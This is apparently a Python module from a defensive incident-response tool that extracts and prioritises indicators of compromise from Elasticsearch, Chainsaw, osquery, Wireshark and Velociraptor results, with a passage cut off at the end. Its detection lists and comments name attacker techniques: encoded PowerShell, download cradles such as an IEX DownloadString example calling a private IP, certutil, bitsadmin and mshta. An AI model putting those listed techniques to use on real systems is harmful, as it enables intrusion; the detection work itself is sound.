"""Smart extraction engine for token-efficient IoC and event extraction."""

import logging
import re
from datetime import datetime, timezone
from typing import Any

from src.clients.common import attack_mapping
from src.storage.models import (
    IoC,
    IoCSource,
    IoCType,
    Severity,
    SourceFindings,
    SourceType,
    TimelineEvent,
)

logger = logging.getLogger(__name__)

# Network IoCs embedded in free text (command lines, script blocks, message blobs) — e.g. a C2
# address inside a PowerShell download cradle `IEX (...).DownloadString('http://10.50.1.99/x')`.
# The structured ip/url fields don't carry these, so the extractor missed the actual C2.
_URL_IN_TEXT_RE = re.compile(r"https?://[^\s'\"<>)\]}]+", re.IGNORECASE)
# Strict dotted-quad: every octet 0-255, so PowerShell version strings (5.1.20348.4294) don't match.
_IP_IN_TEXT_RE = re.compile(r"\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b")


# Pyramid of Pain priority mapping
PYRAMID_PRIORITY = {
    IoCType.HASH: 1,  # Trivial - easily changed
    IoCType.IP: 2,  # Easy - can be changed quickly
    IoCType.DOMAIN: 3,  # Simple - takes some effort
    IoCType.URL: 3,
    IoCType.EMAIL: 3,
    IoCType.USER: 4,  # Annoying - network artifacts
    IoCType.HOSTNAME: 4,
    IoCType.FILE_PATH: 4,
    IoCType.REGISTRY_KEY: 4,
    IoCType.SERVICE: 4,
    IoCType.SCHEDULED_TASK: 4,
    IoCType.PROCESS: 5,  # Challenging - tools
    IoCType.COMMANDLINE: 6,  # Tough - TTPs
    IoCType.OTHER: 3,
}

# Red #3 — Velociraptor benign allowlist. Bulk enumeration tools (autoruns / amcache /
# scheduled_tasks / netstat) emit one row per OS artifact; auto-capturing every row floods
# the investigation (1000+ signed Microsoft/Amazon entries). A row is treated as benign when
# its signature verifies OR a known-good publisher ships from a system directory. Trusted rows
# contribute NO file/hash/registry/service/command/process IoCs (network/identity kept).
_VR_TRUSTED_PUBLISHERS = {
    "microsoft corporation",
    "microsoft windows",
    "microsoft",
    "amazon web services, inc.",
    "amazon.com services llc",
    "amazon.com, inc.",
    "amazon inc.",
    "canonical",
    "canonical ltd.",
    "canonical group limited",
    "velocidex innovations",
    "velocidex",
}
_VR_SYSTEM_DIRS = (
    "c:\\windows\\",
    "c:\\program files\\",
    "c:\\program files (x86)\\",
    "c:\\programdata\\",
    "/usr/",
    "/lib/",
    "/bin/",
    "/sbin/",
    "/snap/",
)
# IoC types suppressed for signature-trusted rows (network/identity types are kept).
_VR_TRUSTED_SUPPRESSED_TYPES = frozenset(
    {
        IoCType.FILE_PATH,
        IoCType.HASH,
        IoCType.REGISTRY_KEY,
        IoCType.SERVICE,
        IoCType.COMMANDLINE,
        IoCType.PROCESS,
    }
)

# Red #3 (shimcache/services extension) — signature-LESS bulk artifacts. shimcache rows carry no
# Signer/Authenticode/Company field, so _vr_row_is_trusted can never suppress them and every OS
# binary path floods the case (a live sweep captured 1000+ shimcache file_path IoCs). A row whose
# path sits in a genuine SYSTEM-BINARY directory is benign-by-location even without a signature.
# Deliberately NARROWER than _VR_SYSTEM_DIRS: excludes C:\ProgramData, C:\Windows\Temp, C:\Users and
# AppData, which are common ATTACKER staging locations (so attacker binaries are still captured).
_VR_SYSTEM_BINARY_DIRS = (
    "c:\\windows\\system32\\",
    "c:\\windows\\syswow64\\",
    "c:\\windows\\winsxs\\",
    "c:\\program files\\",
    "c:\\program files (x86)\\",
    "/usr/bin/",
    "/usr/sbin/",
    "/usr/lib/",
    "/bin/",
    "/sbin/",
    "/lib/",
    "/snap/",
)
# Safety backstop: never let a single VR artifact collection add more than this many IoCs, even
# after the allowlist. IoCs are kept highest-priority-first (post dedup+prioritize); the remainder
# are dropped with a logged count so a signature-less bulk artifact can't balloon the case.
_VR_MAX_IOCS_PER_ARTIFACT = 300

# Live-state VR enumerations (pslist / netstat) list what is ALIVE NOW: a system-path
# process or socket is precisely what an analyst inspects (a live powershell.exe
# -EncodedCommand under System32 is high-signal), so the benign-by-LOCATION filter —
# built to tame signature-less BULK history like shimcache — must NOT suppress them.
# Their own kernel-thread / core-daemon allowlist (_is_vr_noise_value) still trims noise.
_VR_LIVE_STATE_TOOLS = ("pslist", "netstat")

# Command/launch-string fields on a VR row that may carry an executed payload (scheduled
# tasks, autoruns, services), and substrings that mark that payload as attacker-abused.
# A row matching these must NOT be suppressed by signature/location — a signed LOLBin
# launched with an encoded/download payload is trusted by binary but malicious by command.
_VR_COMMAND_FIELDS = ("Command", "ExpandedCommand", "Arguments", "CommandLine", "Launch String")
# High-confidence attacker markers only — deliberately EXCLUDES common-in-benign flags like
# -NoProfile / -ExecutionPolicy Bypass / bare https URLs (the range's SSM/winlogbeat install
# tasks use those), so tightening trust here doesn't re-flood the case with benign OS tasks.
_VR_SUSPICIOUS_CMD_INDICATORS = (
    "-encodedcommand",
    "-enc ",
    "frombase64string",
    "frombase64",
    "[convert]::from",
    "downloadstring",
    "downloadfile",
    ".downloaddata",
    "webclient",
    "invoke-webrequest",
    "iex(",
    "iex ",
    "invoke-expression",
    "certutil",
    "bitsadmin",
    "mshta ",
    "regsvr32 /i:http",
)
# User-writable staging dirs: a task/autorun command that LAUNCHES a payload from one of
# these is attacker-backed even without an encoded/download marker (e.g.
# `cmd.exe /c C:\Users\Public\payload.bat`). Excludes ProgramData / Windows\Temp, where the
# range's benign SSM / installer tasks legitimately run, to avoid re-flooding the case.
_VR_COMMAND_STAGING_DIRS = ("\\users\\public\\", "\\appdata\\", "\\downloads\\", "\\users\\default\\")

# Red #3 (pslist extension) — velociraptor_pslist enumerates EVERY running process, so a
# Linux host floods the case with kernel threads and core OS daemons (a live IR captured
# ~178 such PROCESS IoCs). Linux `comm` names are truncated to 15 chars. Kernel-thread
# prefixes carry ZERO masquerade risk; the exact-name daemon set is deliberately limited to
# unambiguous init/OS services. Shells/interpreters/network tools (bash, sh, python3, curl,
# nc, base64, …) are intentionally ABSENT so attacker tooling is still captured.
_VR_BENIGN_LINUX_PROC_PREFIXES = (
    "kworker",
    "ksoftirqd",
    "migration",
    "rcu_",
    "kthreadd",
    "kdevtmpfs",
    "kcompactd",
    "ksmd",
    "khugepaged",
    "kintegrityd",
    "kblockd",
    "kswapd",
    "watchdog",
    "scsi_",
    "jbd2",
    "ext4-",
    "kauditd",
    "khungtaskd",
    "oom_reaper",
    "writeback",
    "kthrotld",
    "cpuhp",
    "idle_inject",
    "netns",
    "kstrp",
    "ipv6_addrconf",
    "acpi_",
    "ata_sff",
    "mld",
    "devfreq",
    "kverity",
    "irq/",
    "card0-crtc",
    "kblockd",
    "blkcg_punt",
    "kdmflush",
    "raid5wq",
)
_VR_BENIGN_LINUX_PROCS = frozenset(
    {
        "systemd",
        "systemd-journal",
        "systemd-journald",
        "systemd-logind",
        "systemd-udevd",
        "systemd-resolve",
        "systemd-resolved",
        "systemd-network",
        "systemd-networkd",
        "systemd-timesyn",
        "systemd-oomd",
        "(sd-pam)",
        "dbus-daemon",
        "dbus-broker",
        "cron",
        "crond",
        "rsyslogd",
        "snapd",
        "polkitd",
        "polkit",
        "accounts-daemon",
        "agetty",
        "login",
        "multipathd",
        "irqbalance",
        "chronyd",
        "atd",
        "udisksd",
        "networkd-dispat",
        "unattended-upgr",
        "packagekitd",
        "gdm",
        "gdm3",
        "modemmanager",
        "networkmanager",
        "rngd",
        "haveged",
        "thermald",
        "udevadm",
    }
)

# MITRE ATT&CK mapping for Windows Event IDs.
# Re-pointed to the authoritative attack_mapping layer (Gap 4) — the name and the
# {technique, tactic, name} dict shape are preserved for existing consumers
# (dfir_resources resource, summarize_events, timeline extraction).
MITRE_EVENT_MAPPING = {
    code: {"technique": ref.technique, "tactic": ref.tactic, "name": ref.name}
    for code, ref in attack_mapping.EVENT_CODE_MAP.items()
}


class SmartExtractor:
    """Extracts IoCs and events efficiently to minimize storage and tokens."""

    def __init__(self, max_iocs: int = 1000, max_events: int = 100):
        """Initialize the extractor."""
        self.max_iocs = max_iocs
        self.max_events = max_events
        self._seen_values: set[str] = set()

    def reset(self) -> None:
        """Reset the seen values cache."""
        self._seen_values = set()

    def extract_iocs_from_elasticsearch(
        self,
        results: dict[str, Any],
        source_tool: str = "elasticsearch",
        investigation_id: str | None = None,
    ) -> list[IoC]:
        """
        Extract IoCs from Elasticsearch search results.

        Args:
            results: Elasticsearch search results (handles both raw ES and MCP tool formats)
            source_tool: Name of the tool that ran the query
            investigation_id: Associated investigation ID

        Returns:
            List of extracted IoCs
        """
        iocs = []

        # Handle different result formats:
        # 1. Standard ES format: {"hits": {"hits": [...]}}
        # 2. MCP tool format: {"events": [...]} or {"response": {"events": [...]}}
        # 3. Hunt results: {"findings": {...}}
        # 4. Truncated string response (when response was too large)

        hits = []

        # Handle response wrapper (from limit_response_size)
        if "response" in results:
            response = results["response"]
            # Response might be a truncated string when results were too large
            if isinstance(response, str):
                # Try to parse as Python dict literal
                try:
                    import ast

                    response = ast.literal_eval(response)
                except (ValueError, SyntaxError):
                    logger.warning("Could not parse truncated response string")
                    response = {}

            if isinstance(response, dict):
                # MCP tool format with events
                if "events" in response:
                    hits = response.get("events", [])
                # Standard ES format
                elif "hits" in response and isinstance(response.get("hits"), dict):
                    hits = response.get("hits", {}).get("hits", [])

        # Try standard ES format at top level
        if not hits and "hits" in results and isinstance(results.get("hits"), dict):
            hits = results.get("hits", {}).get("hits", [])
        # Direct events array at top level
        elif not hits and "events" in results:
            hits = results.get("events", [])
        # Hunt findings format
        elif not hits and "findings" in results:
            for attack_type, data in results.get("findings", {}).items():
                if isinstance(data, dict) and "events" in data:
                    hits.extend(data.get("events", []))

        for hit in hits:
            # Standard ES format has _source wrapper, MCP tools return events directly
            if "_source" in hit:
                source = hit.get("_source", {})
            else:
                # MCP tools return events without _source wrapper
                source = hit
            extracted = self._extract_from_event(source, SourceType.ELASTICSEARCH, source_tool, investigation_id)
            iocs.extend(extracted)

        # Deduplicate and prioritize
        return self._deduplicate_and_prioritize(iocs)

    def extract_iocs_from_chainsaw(
        self,
        results: dict[str, Any],
        source_tool: str = "chainsaw",
        investigation_id: str | None = None,
    ) -> list[IoC]:
        """
        Extract IoCs from Chainsaw results.

        Args:
            results: Chainsaw hunt results
            source_tool: Name of the tool
            investigation_id: Associated investigation ID

        Returns:
            List of extracted IoCs
        """
        iocs = []
        detections = results.get("detections", [])

        for detection in detections:
            # Extract from detection data
            event_data = detection.get("event", {}) or detection.get("data", {})
            extracted = self._extract_from_event(event_data, SourceType.CHAINSAW, source_tool, investigation_id)

            # Add rule-specific context
            rule_name = detection.get("rule", {}).get("name", "")
            for ioc in extracted:
                if rule_name:
                    ioc.tags.append(f"rule:{rule_name}")

            iocs.extend(extracted)

        return self._deduplicate_and_prioritize(iocs)

    def extract_iocs_from_osquery(
        self,
        results: dict[str, Any],
        source_tool: str = "osquery",
        investigation_id: str | None = None,
    ) -> list[IoC]:
        """Extract IoCs from osquery rows ({"data": [{col: val}, ...]} or a bare list).

        osquery column names map cleanly to IoC types; routes through _create_ioc so
        the Phase 0 ATT&CK enrich() fires (content from cmdline, etc.).
        """
        if isinstance(results, list):
            rows = results
        elif isinstance(results, dict):
            rows = results.get("data") or results.get("events") or []
        else:
            rows = []

        # osquery column -> (IoCType, context tag). First non-empty wins per row.
        col_map: list[tuple[list[str], IoCType, str]] = [
            (["sha256", "sha1", "md5"], IoCType.HASH, "hash"),
            (["remote_address", "address", "destination"], IoCType.IP, "network"),
            (["username", "user"], IoCType.USER, "user"),
            (["cmdline", "command"], IoCType.COMMANDLINE, "commandline"),
            (["path", "binary_path"], IoCType.FILE_PATH, "filepath"),
            (["name"], IoCType.PROCESS, "process"),
        ]
        iocs: list[IoC] = []
        for row in rows:
            if not isinstance(row, dict):
                continue
            content = row.get("cmdline") or row.get("command") or ""
            for cols, ioc_type, tag in col_map:
                for col in cols:
                    value = row.get(col)
                    if not value or not isinstance(value, str):
                        continue
                    value = value.strip()
                    if not value or not self._is_valid_ioc(value, ioc_type):
                        continue
                    ctx: dict[str, Any] = {"field": col, "artifact_type": tag}
                    if content:
                        ctx["content"] = content
                    iocs.append(
                        self._create_ioc(value, ioc_type, SourceType.OSQUERY, source_tool, investigation_id, ctx)
                    )
                    break  # one IoC per column-group per row
        return self._deduplicate_and_prioritize(iocs)

    def extract_iocs_from_wireshark(
        self,
        results: dict[str, Any],
        source_tool: str = "wireshark",
        investigation_id: str | None = None,
    ) -> list[IoC]:
        """
        Extract IoCs from Wireshark/tshark results.

        Args:
            results: Wireshark analysis results
            source_tool: Name of the tool
            investigation_id: Associated investigation ID

        Returns:
            List of extracted IoCs
        """
        iocs = []
        packets = results.get("packets", []) or results.get("flows", [])

        for packet in packets:
            # Extract network-specific IoCs
            if "ip.src" in packet or "source_ip" in packet:
                ip = packet.get("ip.src") or packet.get("source_ip")
                if ip and self._is_valid_ioc(ip, IoCType.IP):
                    iocs.append(
                        self._create_ioc(
                            ip, IoCType.IP, SourceType.WIRESHARK, source_tool, investigation_id, {"direction": "source"}
                        )
                    )

            if "ip.dst" in packet or "dest_ip" in packet:
                ip = packet.get("ip.dst") or packet.get("dest_ip")
                if ip and self._is_valid_ioc(ip, IoCType.IP):
                    iocs.append(
                        self._create_ioc(
                            ip,
                            IoCType.IP,
                            SourceType.WIRESHARK,
                            source_tool,
                            investigation_id,
                            {"direction": "destination"},
                        )
                    )

            if "dns.qry.name" in packet:
                domain = packet.get("dns.qry.name")
                if domain and self._is_valid_ioc(domain, IoCType.DOMAIN):
                    iocs.append(
                        self._create_ioc(
                            domain,
                            IoCType.DOMAIN,
                            SourceType.WIRESHARK,
                            source_tool,
                            investigation_id,
                            {"query_type": "dns"},
                        )
                    )

        return self._deduplicate_and_prioritize(iocs)

    def extract_iocs_from_velociraptor(
        self,
        results: dict[str, Any],
        source_tool: str = "velociraptor",
        investigation_id: str | None = None,
        artifact: str | None = None,
    ) -> list[IoC]:
        """
        Extract IoCs from Velociraptor artifact collection results.

        Velociraptor results arrive as a list of dicts (from VQL queries) or
        a dict with an "events" key wrapping that list. Field names vary by
        artifact type, so we map common Velociraptor fields to IoC types.

        Args:
            results: Velociraptor collection results
            source_tool: Name of the tool that ran the query
            investigation_id: Associated investigation ID
            artifact: Canonical Velociraptor artefact name (e.g.
                "Windows.System.TaskScheduler") for ATT&CK mapping; falls back
                to results["artifact"] when present

        Returns:
            List of extracted IoCs
        """
        iocs: list[IoC] = []

        if artifact is None and isinstance(results, dict):
            artifact = results.get("artifact")

        # Normalize: results may be a list or a dict wrapping a list
        events: list[dict[str, Any]] = []
        if isinstance(results, list):
            events = results
        elif isinstance(results, dict):
            if "events" in results:
                events = results.get("events", [])
            elif "response" in results and isinstance(results["response"], list):
                events = results["response"]
            else:
                # Single result dict
                events = [results]

        # Field mapping: Velociraptor field -> (IoCType, context_tag)
        vr_field_map: list[tuple[list[str], IoCType, str]] = [
            # Process fields
            (["Name", "Exe", "Binary", "process.name"], IoCType.PROCESS, "process"),
            # Command line fields ("Launch String" = Windows.Sysinternals.Autoruns command column)
            (["CommandLine", "command_line", "ExpandedCommand", "Launch String"], IoCType.COMMANDLINE, "commandline"),
            # File path fields ("Image Path" = Autoruns executable column — note the SPACE)
            (
                ["FullPath", "OSPath", "Path", "AbsoluteExePath", "DownloadedFilePath", "Image Path", "ImagePath"],
                IoCType.FILE_PATH,
                "filepath",
            ),
            # IP address fields
            (["Laddr", "Raddr"], IoCType.IP, "network"),
            # Hash fields (Autoruns emits SHA-1 / SHA-256 / MD5 with hyphens)
            (
                ["SHA1", "Hash", "FileHash", "HashServiceExe", "HashServiceDll", "MD5", "SHA-1", "SHA-256"],
                IoCType.HASH,
                "hash",
            ),
            # User fields
            (["Username", "User", "UserId", "UserAccount"], IoCType.USER, "user"),
            # Hostname fields
            (["Hostname", "Fqdn"], IoCType.HOSTNAME, "host"),
            # Service fields
            (["ServiceDll", "DisplayName"], IoCType.SERVICE, "service"),
            # URL fields
            (["HostUrl", "ReferrerUrl"], IoCType.URL, "url"),
            # Registry key fields ("Entry Location" = Autoruns autostart key, e.g. HKLM\...\Run)
            (["Key", "KeyPath", "MountPoint", "Entry Location"], IoCType.REGISTRY_KEY, "registry"),
        ]

        # Benign de-noise (by-signature AND by-location) is for BULK enumerations
        # (shimcache/services/autoruns), where signed OS binaries flood the case. It must
        # NOT run on live-state enumerations (pslist/netstat): a running process/socket is
        # inherently relevant, and most live processes are Authenticode-TRUSTED — so the
        # signature filter alone would drop a live `powershell.exe -EncodedCommand`
        # (verified on the range: 76 pslist rows -> 1 IoC before this). Kernel threads /
        # core daemons on live state are still trimmed by _is_vr_noise_value + the 300 cap.
        tool_lc = (source_tool or "").lower()
        live_state = any(t in tool_lc for t in _VR_LIVE_STATE_TOOLS)

        for event in events:
            if not isinstance(event, dict):
                continue

            event_code = event.get("EventID") or event.get("EventId")
            # Live-state rows are never benign-suppressed; bulk artifacts are suppressed by
            # signature (Signer/publisher) OR by system-binary location — UNLESS the row
            # carries a suspicious command payload. A scheduled task / autorun that launches
            # a SIGNED LOLBin (e.g. powershell.exe -EncodedCommand ...) is Authenticode-trusted
            # by binary but malicious by command, so it must not be dropped on signature alone.
            row_benign = (
                (not live_state)
                and not self._vr_row_has_suspicious_command(event)
                and (self._vr_row_is_trusted(event) or self._vr_row_is_system_binary(event))
            )

            for fields, ioc_type, context_tag in vr_field_map:
                # Red #3: benign OS rows contribute no file/hash/registry/service/command/
                # process IoCs — that is the benign bulk-enumeration noise.
                if row_benign and ioc_type in _VR_TRUSTED_SUPPRESSED_TYPES:
                    continue
                for field in fields:
                    value = event.get(field)
                    if not value or not isinstance(value, str):
                        continue
                    value = value.strip()
                    if not value:
                        continue

                    # Validate value for the target IoC type
                    if not self._is_valid_ioc(value, ioc_type):
                        continue

                    # Red #3: drop never-useful OS-internal noise values that survive
                    # validation (svchost -k lines, HKCR\CLSID GUIDs, bare module names).
                    if self._is_vr_noise_value(value, ioc_type):
                        continue

                    context: dict[str, Any] = {"field": field, "artifact_type": context_tag}
                    if artifact:
                        context["artifact"] = artifact
                    if event_code:
                        context["event_code"] = str(event_code)

                    iocs.append(
                        self._create_ioc(
                            value,
                            ioc_type,
                            SourceType.VELOCIRAPTOR,
                            source_tool,
                            investigation_id,
                            context,
                        )
                    )

        deduped = self._deduplicate_and_prioritize(iocs)
        # Safety backstop after the allowlist: a signature-less bulk artifact can still emit a
        # large number of distinct suspicious-path IoCs. Keep the highest-priority ones (deduped
        # is already sorted priority-first) and drop the tail with a logged count.
        if len(deduped) > _VR_MAX_IOCS_PER_ARTIFACT:
            logger.warning(
                "VR artifact %s produced %d IoCs; capping to %d (dropped %d lowest-priority) "
                "to avoid flooding the investigation.",
                artifact or source_tool,
                len(deduped),
                _VR_MAX_IOCS_PER_ARTIFACT,
                len(deduped) - _VR_MAX_IOCS_PER_ARTIFACT,
            )
            deduped = deduped[:_VR_MAX_IOCS_PER_ARTIFACT]
        return deduped

    @staticmethod
    def _vr_row_is_trusted(event: dict[str, Any]) -> bool:
        """True when a Velociraptor enumeration row is benign-by-signature (Red #3).

        Strong signals only: an explicit signature verdict (Autoruns ``Signer`` =
        ``(Verified) …`` or Authenticode ``Trusted`` == ``trusted``), OR a known-good
        publisher whose binary ships from a system directory. Metadata-only ``Company``
        on a non-system path is NOT trusted, so masquerading (e.g. evil.exe claiming
        'Microsoft' in C:\\Users\\Public) is still captured.
        """
        if not isinstance(event, dict):
            return False

        signer = str(event.get("Signer") or "").strip().lower()
        if signer.startswith("(verified)"):
            return True

        auth = event.get("Authenticode")
        if isinstance(auth, dict) and str(auth.get("Trusted") or "").strip().lower() == "trusted":
            return True
        if str(event.get("Authenticode.Trusted") or "").strip().lower() == "trusted":
            return True

        vendor = str(event.get("Company") or event.get("Publisher") or "").strip().lower()
        path = (
            str(
                event.get("EntryPath")
                or event.get("Image Path")
                or event.get("OSPath")
                or event.get("Path")
                or event.get("Exe")
                or ""
            )
            .strip()
            .lower()
        )
        if vendor in _VR_TRUSTED_PUBLISHERS and any(path.startswith(d) for d in _VR_SYSTEM_DIRS):
            return True
        return False

    # Canonical OS-shipped scheduled-task namespace — Microsoft's own tasks live under here.
    _OS_MANAGED_TASK_DIRS = (
        "\\system32\\tasks\\microsoft\\windows\\",
        "\\syswow64\\tasks\\microsoft\\windows\\",
    )

    @classmethod
    def _vr_timeline_row_is_benign(cls, event: dict[str, Any], artefact: str | None) -> bool:
        """True for benign OS bulk-enumeration rows that must NOT become persistence timeline
        events (Red #3 timeline parity).

        Two benign signals:
          (a) signature-trusted row (verified Microsoft/Amazon binary — see _vr_row_is_trusted);
          (b) a scheduled task that is an OS-shipped COM-handler task: it lives under the
              ``\\Microsoft\\Windows\\`` task namespace AND is a pure COM handler (empty
              ``Command`` + a ``ComHandler`` GUID). Windows ships hundreds of these with no
              signature metadata, so (a) alone missed them.

        Deliberately conservative: a task with a ``Command``/``Arguments`` pointing at a
        payload is NEVER treated as benign here — even inside the OS namespace — so a
        payload-backed masquerade is still captured. Judged by path + content, not name.
        """
        # A payload-backed row (signed LOLBin launched with an abused command) is never
        # benign — check the command BEFORE trusting the binary signature.
        if cls._vr_row_has_suspicious_command(event):
            return False
        if cls._vr_row_is_trusted(event):
            return True
        if artefact == "Windows.System.TaskScheduler":
            path = str(event.get("OSPath") or "").lower().replace("/", "\\")
            in_os_namespace = any(seg in path for seg in cls._OS_MANAGED_TASK_DIRS)
            command = str(event.get("Command") or event.get("ExpandedCommand") or "").strip()
            com_handler = str(event.get("ComHandler") or "").strip()
            if in_os_namespace and not command and com_handler:
                return True
        return False

    @staticmethod
    def _vr_row_has_suspicious_command(event: dict[str, Any]) -> bool:
        """True when a VR row's command/launch-string carries an attacker-abuse marker
        (encoded PowerShell, download cradle, LOLBin download). Such a row must never be
        suppressed by signature or location — the binary may be a signed LOLBin, but the
        command is the attack (Codex P1)."""
        if not isinstance(event, dict):
            return False
        blob = " ".join(str(event.get(f) or "") for f in _VR_COMMAND_FIELDS).lower()
        if not blob.strip():
            return False
        return any(ind in blob for ind in _VR_SUSPICIOUS_CMD_INDICATORS) or any(
            d in blob for d in _VR_COMMAND_STAGING_DIRS
        )

    @staticmethod
    def _vr_row_is_system_binary(event: dict[str, Any]) -> bool:
        """True when the row's path is in a genuine system-BINARY directory.

        Complements _vr_row_is_trusted for signature-less bulk artifacts (shimcache,
        or services with no Signer): an unsigned binary under System32 / SysWOW64 /
        WinSxS / Program Files (or /usr, /bin, /snap ... on Linux) is benign-by-location.
        Deliberately excludes ProgramData / Windows\\Temp / Users / AppData so attacker
        staging in those locations is still captured.
        """
        if not isinstance(event, dict):
            return False
        path = (
            str(
                event.get("EntryPath")
                or event.get("Image Path")
                or event.get("OSPath")
                or event.get("Path")
                or event.get("Exe")
                or ""
            )
            .strip()
            .lower()
        )
        if not path:
            return False
        return any(path.startswith(d) for d in _VR_SYSTEM_BINARY_DIRS)

    @staticmethod
    def _is_vr_noise_value(value: str, ioc_type: IoCType) -> bool:
        """True for never-useful OS-internal values that survive type validation (Red #3):
        svchost service-host lines, ``HK*\\...\\CLSID\\{GUID}`` registrations, environment-var
        launch strings, and bare module names (kernel32.dll) with no path."""
        import re

        v = value.strip()
        low = v.lower()

        if ioc_type == IoCType.COMMANDLINE:
            if "svchost.exe -k" in low or "svchost.exe -k" in low.replace("  ", " "):
                return True
            if low.startswith("%systemroot%") or low.startswith("%windir%") or low.startswith("%systemdrive%"):
                return True
            if low.startswith(("hkcr\\", "hklm\\", "hkcu\\", "hku\\", "hkey_")):
                return True
            if re.fullmatch(r"[\w .+-]+\.(dll|sys|drv|acm|cpl|ocx)", v):
                return True
        if ioc_type == IoCType.REGISTRY_KEY:
            if "clsid\\{" in low:
                return True
        if ioc_type == IoCType.PROCESS:
            # pslist kernel threads + core OS daemons (Red #3 pslist extension).
            base = low.rsplit("/", 1)[-1] if low.startswith("/") else low
            if any(low.startswith(p) or base.startswith(p) for p in _VR_BENIGN_LINUX_PROC_PREFIXES):
                return True
            if low in _VR_BENIGN_LINUX_PROCS or base in _VR_BENIGN_LINUX_PROCS:
                return True

        return False

    # Windows Security "message" text patterns -> IoC type. The localised event
    # text carries fields not always present as structured columns on legacy
    # (non-ECS) indices, so we mine it as a fallback.
    _MESSAGE_PATTERNS: list[tuple[str, IoCType]] = [
        (r"Source Network Address:\s*([0-9a-fA-F:.]+)", IoCType.IP),
        (r"Account Name:\s*([^\s\\]+)", IoCType.USER),
        (r"New Process Name:\s*(.+?)(?:\r?\n|$)", IoCType.FILE_PATH),
    ]

    def _extract_iocs_from_message(self, message: str | None) -> list[tuple[IoCType, str]]:
        """Mine IoCs from a Windows Security event 'message' blob (legacy fallback)."""
        import re

        if not message or not isinstance(message, str):
            return []
        out: list[tuple[IoCType, str]] = []
        for pattern, ioc_type in self._MESSAGE_PATTERNS:
            for match in re.finditer(pattern, message):
                value = match.group(1).strip()
                if value and self._is_valid_ioc(value, ioc_type):
                    out.append((ioc_type, value))
        return out

    def _extract_from_event(
        self,
        event: dict[str, Any],
        source_type: SourceType,
        source_tool: str,
        investigation_id: str | None,
    ) -> list[IoC]:
        """Extract IoCs from a single event."""
        iocs = []

        # Event-level mapping signals: looked up once and folded into every
        # IoC's context so attack_mapping.enrich can tag at create time.
        event_code = (
            self._get_nested(event, "event.code") or event.get("code") or self._get_nested(event, "winlog.event_id")
        )
        # process.args (auditbeat/ECS) holds the command as an array — join it in, else a
        # Linux `process.args=["curl","http://10.50.1.99/x"]` yields no embedded URL/IP IoC.
        args_val = self._get_nested_list(event, "process.args")
        args_str = " ".join(str(a) for a in args_val) if isinstance(args_val, list) else ""
        content = " ".join(
            part
            for part in (
                event.get("message"),
                self._get_nested(event, "process.command_line"),
                self._get_nested(event, "winlog.event_data.CommandLine"),
                args_str,
            )
            if part and isinstance(part, str)
        )

        def _ctx(field: str) -> dict[str, Any]:
            ctx: dict[str, Any] = {"field": field}
            if event_code:
                ctx["event_code"] = str(event_code)
            if content:
                ctx["content"] = content
            return ctx

        # IP addresses
        for ip_field in [
            "source.ip",
            "destination.ip",
            "client.ip",
            "server.ip",
            "host.ip",
            "src_ip",
            "dst_ip",
            "remote_ip",
            "IpAddress",
            "winlog.event_data.IpAddress",
            "related.ip",
        ]:
            ip_value = self._get_nested_list(event, ip_field)
            if ip_value:
                # Handle both single values and lists
                ip_list = ip_value if isinstance(ip_value, list) else [ip_value]
                for ip in ip_list:
                    if ip and self._is_valid_ioc(str(ip), IoCType.IP):
                        iocs.append(
                            self._create_ioc(
                                str(ip), IoCType.IP, source_type, source_tool, investigation_id, _ctx(ip_field)
                            )
                        )

        # Network IoCs embedded in command/message/script text — the structured ip/url fields
        # don't carry a C2 address written inside a download cradle or an exfil POST body.
        if content:
            for url in _URL_IN_TEXT_RE.findall(content):
                if self._is_valid_ioc(url, IoCType.URL):
                    iocs.append(
                        self._create_ioc(
                            url, IoCType.URL, source_type, source_tool, investigation_id, _ctx("content:url")
                        )
                    )
            for ip in _IP_IN_TEXT_RE.findall(content):
                if self._is_valid_ioc(ip, IoCType.IP):
                    iocs.append(
                        self._create_ioc(ip, IoCType.IP, source_type, source_tool, investigation_id, _ctx("content:ip"))
                    )

        # Usernames
        for user_field in [
            "user.name",
            "winlog.event_data.TargetUserName",
            "winlog.event_data.SubjectUserName",
            "winlog.event_data.User",
            "related.user",
            "User",
            "user",
        ]:
            user = self._get_nested(event, user_field)
            if user and self._is_valid_ioc(user, IoCType.USER):
                iocs.append(
                    self._create_ioc(user, IoCType.USER, source_type, source_tool, investigation_id, _ctx(user_field))
                )

        # Hostnames
        for host_field in ["host.name", "host.hostname", "ComputerName", "winlog.computer_name", "hostname"]:
            host = self._get_nested(event, host_field)
            if host and self._is_valid_ioc(host, IoCType.HOSTNAME):
                iocs.append(
                    self._create_ioc(
                        host, IoCType.HOSTNAME, source_type, source_tool, investigation_id, _ctx(host_field)
                    )
                )

        # Processes
        for proc_field in [
            "process.name",
            "winlog.event_data.NewProcessName",
            "winlog.event_data.Image",
            "process.executable",
        ]:
            proc = self._get_nested(event, proc_field)
            if proc and self._is_valid_ioc(proc, IoCType.PROCESS):
                iocs.append(
                    self._create_ioc(
                        proc, IoCType.PROCESS, source_type, source_tool, investigation_id, _ctx(proc_field)
                    )
                )

        # Command lines (TTPs - highest priority)
        for cmd_field in [
            "process.command_line",
            "winlog.event_data.CommandLine",
            "winlog.event_data.ParentCommandLine",
        ]:
            cmd = self._get_nested(event, cmd_field)
            if cmd and self._is_valid_ioc(cmd, IoCType.COMMANDLINE):
                iocs.append(
                    self._create_ioc(
                        cmd, IoCType.COMMANDLINE, source_type, source_tool, investigation_id, _ctx(cmd_field)
                    )
                )

        # Hashes
        for hash_field in ["file.hash.sha256", "file.hash.md5", "file.hash.sha1", "winlog.event_data.Hashes"]:
            hash_val = self._get_nested(event, hash_field)
            if hash_val and self._is_valid_ioc(hash_val, IoCType.HASH):
                iocs.append(
                    self._create_ioc(
                        hash_val, IoCType.HASH, source_type, source_tool, investigation_id, _ctx(hash_field)
                    )
                )

        # File paths
        for path_field in ["file.path", "winlog.event_data.TargetFilename", "process.executable"]:
            path = self._get_nested(event, path_field)
            if path and self._is_valid_ioc(path, IoCType.FILE_PATH):
                iocs.append(
                    self._create_ioc(
                        path, IoCType.FILE_PATH, source_type, source_tool, investigation_id, _ctx(path_field)
                    )
                )

        # Registry keys
        for reg_field in ["registry.path", "winlog.event_data.TargetObject"]:
            reg = self._get_nested(event, reg_field)
            if reg and self._is_valid_ioc(reg, IoCType.REGISTRY_KEY):
                iocs.append(
                    self._create_ioc(
                        reg, IoCType.REGISTRY_KEY, source_type, source_tool, investigation_id, _ctx(reg_field)
                    )
                )

        # Fallback: mine the localised 'message' text for fields that legacy
